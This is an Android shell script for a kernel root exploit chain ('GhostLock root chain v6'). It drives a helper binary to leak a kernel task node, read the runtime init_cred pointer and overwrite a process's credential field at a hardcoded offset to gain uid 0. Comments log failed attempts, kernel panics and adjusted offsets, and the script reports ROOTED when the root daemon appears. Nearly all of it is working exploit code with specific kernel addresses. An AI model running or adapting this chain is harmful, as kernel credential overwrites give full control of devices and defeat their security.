#!/system/bin/sh
# chain6.sh — GhostLock root chain v6 (device side, ONE adb shell, 20261128).
# Usage: chain6.sh <tag>   (tag = unique per attempt, e.g. a7t1)
#
# Ruling (device owner 519b5d78, after 7/7 panics of chain5 in the
# check/swap window, all with the leak completed — dumps/chain5-att*-fail):
#   1. RETURN TO THE MORNING-PROVEN SHAPE (4x successes, NEW-SESSION-PROMPT
#      §4.2): leak -> RUNTIME init_cred read -> swap with the RUNTIME value
#      (--raw). chain5's swap used the STATIC init_cred + slide form, which
#      was NEVER validated (auto_root/chain4 log: two "no result" rounds,
#      zero successes) — that deviation is the prime suspect.
#   2. THE COMM SELF-CHECK IS DROPPED (commander option a, board 07:50):
#      as a displacement guard it was incomplete anyway (its erase collateral
#      writes into the leaked node's task BEFORE the comm verdict is parsed,
#      so a freed node was corrupted regardless); the daemon-not-up verdict
#      covers the displacement case. It was also the only unvalidated staging
#      sitting exactly in the panic window.
#   3. EVERY STEP APPENDS A SYNCED STAGE MARKER (c6_<tag>.marks) so the next
#      panic identifies its stage unambiguously (chain5's unsynced c5.out was
#      lost to the page cache on every panic).
# Per-attempt unique log names: nothing is ever wiped, panic scenes persist.
NS=y7sf
D=/data/local/tmp
TAG=${1:-x}
cd $D || exit 1
mark() { echo "$(date +%H:%M:%S) [$TAG] $*" >> $D/c6_$TAG.marks; sync; }

mark "chain6 start"
setprop debug.$NS.cmd -
setprop debug.$NS.meta -
setprop debug.$NS.daemon -

# 1) keeper: *(boot_id .data) = &init_task.tasks.prev  ->  tasks.tail node
#    (morning-proven leak, unchanged)
nohup ./g4y7s_w32 --keeper --uid0 --ns $NS --act --fork-after 1200 \
      --wptr 0xffffff8009dfc250 0xffffff8009eaa630 --log $D/c6_$TAG.keep.log \
      >/dev/null 2>&1 &
mark "keeper launched"
# fork-free quiet period: covers the keeper staging window (~15-45 s); any
# task created between the act-thread spawn and its gadget read (120 ms)
# displaces the tasks.tail leak.
sleep 55
node=
i=0
while [ $i -lt 15 ]; do
    node=$(grep -o 'node=0x[0-9a-f]*' c6_$TAG.keep.log 2>/dev/null | tail -1 | cut -d= -f2)
    [ -n "$node" ] && break
    sleep 3
    i=$((i + 1))
done
mark "node=$node"
[ -z "$node" ] && { echo "FAIL no-node"; exit 2; }

# 2) runtime init_cred read (morning-proven step 2): boot_id .data points at
#    &init_task.real_cred; the process prints its own gadget payload
#    (stderr is unbuffered, so parsing the .out is panic-safe).
#    Collateral: init_task.cred(+0x648) = boot_id .data slot (morning-tolerated).
./g4y7s_w32 --wptr 0xffffff8009dfc380 0xffffff8009eaa630 --log $D/c6_$TAG.cred.log \
      > $D/c6_$TAG.cred.out 2>&1
pay=$(grep -o 'payload=0x[0-9a-f]*' c6_$TAG.cred.out | tail -1 | cut -d= -f2)
mark "credread payload=$pay"
case "$pay" in
0xffffff*) ;;
*) echo "FAIL credread $pay"; exit 5;;
esac

# 3) swap: *(node-0x508+0x640) = <runtime init_cred>  (both --raw)
#    +0x640 is the offset that flips getuid (vendor layout, G4-ROOT-ROUTE §3;
#    the tool's own +0x800 label is wrong). Collateral: init_cred+8 (gid
#    field) = target address — morning-proven harmless (getgid reports it).
L=$(printf '0x%x' $((node - 0x508 + 0x640)))
mark "swap L=$L X=$pay"
./g4y7s_w32 --wptr $pay $L --raw --log $D/c6_$TAG.swap.log > $D/c6_$TAG.swap.out 2>&1
mark "swap fired"
sleep 6
d=$(getprop debug.$NS.daemon)
mark "daemon=$d"
[ "$d" != "i7rootd" ] && { echo "FAIL no-daemon d=$d"; exit 4; }
echo "ROOTED"
mark "ROOTED"
